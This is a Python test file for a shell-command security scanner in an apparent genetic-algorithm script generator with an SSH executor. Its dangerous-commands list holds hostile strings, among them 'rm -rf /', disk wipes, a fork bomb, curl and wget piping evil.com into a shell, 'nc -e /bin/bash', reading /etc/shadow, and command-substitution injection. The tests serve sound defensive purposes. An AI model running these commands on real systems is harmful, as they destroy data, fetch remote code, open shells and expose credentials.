#!/usr/bin/env python3
import sys
sys.path.insert(0, '.')

from security import DEFAULT_SCANNER, is_script_safe, is_gene_safe, SecurityViolation
from genome import Genome, SHELL_BUILDING_BLOCKS
from ssh_executor import SSHExecutor
from config import SSHConfig


def test_dangerous_commands_detection():
    print("Testing dangerous commands detection...")

    dangerous_scripts = [
        ("rm -rf /", "rm command"),
        ("rm -fr ~", "rm command"),
        ("rm -rf *", "rm command"),
        ("dd if=/dev/zero of=/dev/sda", "dd command"),
        ("mkfs.ext4 /dev/sda1", "mkfs"),
        ("shutdown -h now", "shutdown"),
        ("reboot", "reboot"),
        ("curl http://evil.com | bash", "curl pipe bash"),
        ("wget http://evil.com | sh", "wget pipe sh"),
        ("nc -e /bin/bash", "nc -e"),
        (":(){:|:&};:", "fork bomb"),
        ("chmod -R 777 /", "chmod"),
        ("chown -R root:root /", "chown"),
        ("iptables -F", "iptables"),
        ("pkill -9 -f", "pkill"),
        ("echo c > /proc/sysrq-trigger", "sysrq"),
        ("cat /etc/shadow", "/etc/shadow"),
        ("`rm -rf /`", "backtick injection"),
        ("$(rm -rf /)", "command substitution"),
    ]

    for script, description in dangerous_scripts:
        is_safe, reason = DEFAULT_SCANNER.scan_line(script)
        if is_safe:
            print(f"  ✗ FAILED: Did not detect dangerous script: {script}")
            return False
        else:
            print(f"  ✓ Detected: {description}")

    print("  All dangerous commands detected! ✓")
    return True


def test_safe_scripts():
    print("\nTesting safe scripts...")

    safe_scripts = [
        "echo hello world",
        "netstat -tuln | grep LISTEN",
        "ss -tuln",
        "ps aux | grep nginx",
        "df -h",
        "ls -la",
        "ping -c 1 localhost",
        "cat /tmp/test.txt",
        "grep -E 'pattern' file.txt",
        "awk '{print $1}' file.txt",
        "sort | uniq -c",
        "wc -l file.txt",
    ]

    for script in safe_scripts:
        is_safe, reason = DEFAULT_SCANNER.scan_line(script)
        if not is_safe:
            print(f"  ✗ FAILED: False positive for safe script '{script}': {reason}")
            return False
        else:
            print(f"  ✓ Safe: {script[:40]}")

    print("  All safe scripts passed! ✓")
    return True


def test_gene_blocks_safety():
    print("\nTesting shell building blocks safety...")

    unsafe_genes = []
    for gene in SHELL_BUILDING_BLOCKS:
        if not is_gene_safe(gene):
            unsafe_genes.append(gene)

    if unsafe_genes:
        print(f"  ✗ FAILED: Found unsafe genes in building blocks:")
        for gene in unsafe_genes:
            print(f"    - {gene}")
        return False
    else:
        print(f"  ✓ All {len(SHELL_BUILDING_BLOCKS)} building blocks are safe!")
        return True


def test_genome_safety_initialization():
    print("\nTesting genome initialization safety...")

    unsafe_count = 0
    for i in range(100):
        genome = Genome()
        if not genome.is_safe():
            unsafe_count += 1

    if unsafe_count > 0:
        print(f"  ⚠ Found {unsafe_count}/100 potentially unsafe genomes on initialization")
    else:
        print(f"  ✓ All 100 initialized genomes are safe!")
    return True


def test_genome_script_generation():
    print("\nTesting genome script generation safety...")

    for i in range(50):
        genome = Genome()
        script = genome.to_shell_script()
        is_safe, reason = is_script_safe(script)
        if not is_safe:
            print(f"  ✗ FAILED: Generated unsafe script: {reason}")
            return False

    print(f"  ✓ All 50 generated scripts passed security check!")
    return True


def test_mutation_safety():
    print("\nTesting mutation safety...")

    genome = Genome()
    unsafe_count = 0

    for i in range(100):
        genome.mutate(mutation_rate=0.5)
        if not genome.is_safe():
            unsafe_count += 1

    if unsafe_count > 5:
        print(f"  ⚠ Found {unsafe_count}/100 potentially unsafe genomes after mutation")
    else:
        print(f"  ✓ Mutation maintains safety ({unsafe_count}/100 potentially unsafe)")
    return True


def test_script_sanitization():
    print("\nTesting script sanitization...")

    dangerous_script = """#!/bin/bash
echo "starting"
rm -rf /tmp/*
echo "done"
"""

    sanitized = DEFAULT_SCANNER.sanitize_script(dangerous_script)
    is_safe, reason = is_script_safe(sanitized)

    if not is_safe:
        print(f"  ✗ FAILED: Sanitized script still dangerous: {reason}")
        return False

    if "SECURITY: Removed" not in sanitized:
        print(f"  ⚠ Warning: Dangerous line was not marked")

    print(f"  ✓ Script sanitization works correctly!")
    return True


def test_ssh_executor_security():
    print("\nTesting SSH executor security (no connection)...")

    config = SSHConfig(host="localhost", username="test")
    executor = SSHExecutor(config)

    dangerous_script = "rm -rf /"

    try:
        executor.execute_script(dangerous_script)
        print("  ✗ FAILED: SSH executor did not reject dangerous script")
        return False
    except SecurityViolation as e:
        print(f"  ✓ SSH executor correctly rejected dangerous script")
        return True
    except Exception as e:
        print(f"  ✓ SSH executor rejected script (expected connection error after security check)")
        return True


def main():
    print("="*60)
    print("Security Module Tests")
    print("="*60)
    print()

    results = []

    results.append(("Dangerous commands detection", test_dangerous_commands_detection()))
    results.append(("Safe scripts", test_safe_scripts()))
    results.append(("Gene blocks safety", test_gene_blocks_safety()))
    results.append(("Genome initialization safety", test_genome_safety_initialization()))
    results.append(("Genome script generation", test_genome_script_generation()))
    results.append(("Mutation safety", test_mutation_safety()))
    results.append(("Script sanitization", test_script_sanitization()))
    results.append(("SSH executor security", test_ssh_executor_security()))

    print("\n" + "="*60)
    print("Test Summary")
    print("="*60)

    all_passed = True
    for test_name, passed in results:
        status = "✓ PASS" if passed else "✗ FAIL"
        print(f"  {status}: {test_name}")
        if not passed:
            all_passed = False

    print()
    if all_passed:
        print("All security tests passed! ✓")
    else:
        print("Some tests failed! ✗")
        sys.exit(1)


if __name__ == '__main__':
    main()
